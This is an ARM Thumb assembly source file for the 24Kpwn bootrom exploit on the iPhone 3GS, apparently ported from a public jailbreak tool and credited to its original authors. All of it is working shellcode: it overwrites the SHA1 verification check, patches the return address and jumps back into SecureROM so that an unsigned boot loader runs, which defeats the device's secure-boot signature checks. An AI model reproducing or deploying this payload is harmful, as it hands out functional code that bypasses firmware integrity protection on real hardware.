@ 24Kpwn shellcode for S5L8920 (iPhone 3GS) old bootrom, iBoot-359.3.
@ Ported from axi0mX/ipwndfu src/24Kpwn-shellcode.S.
@ Credit: 24Kpwn (0x24000 segment overflow) by chronic, CPICH, ius,
@ MuscleNerd, Planetbeing, pod2g, posixninja, et al.
@
@ Runs from the oversized LLB IMG3 after the certificate overflow redirects
@ execution here. Disables the SHA1 check, fixes up LR, and returns into
@ SecureROM just before the DATA tag is decrypted so the unsigned LLB loads.

.set SHA1_DWORD_ADDRESS, 0x840241cc
.set SHA1_DWORD_VALUE,   0x80100040
.set NEW_LR_ADDRESS,     0x84033f18
.set NEW_LR_VALUE,       0x2655
.set NEW_PC_VALUE,       0x21ed

.text
.code 16
.thumb_func
.global _start
_start:
    ldr  r0, =SHA1_DWORD_ADDRESS
    ldr  r1, =SHA1_DWORD_VALUE
    str  r1, [r0]                    @ *SHA1_DWORD_ADDRESS = SHA1_DWORD_VALUE
    ldr  r0, =NEW_LR_ADDRESS
    movw r1, #NEW_LR_VALUE
    str  r1, [r0]                    @ *NEW_LR_ADDRESS = NEW_LR_VALUE
    add  sp, sp, #0x48
    movw r0, #NEW_PC_VALUE
    bx   r0                          @ goto NEW_PC_VALUE
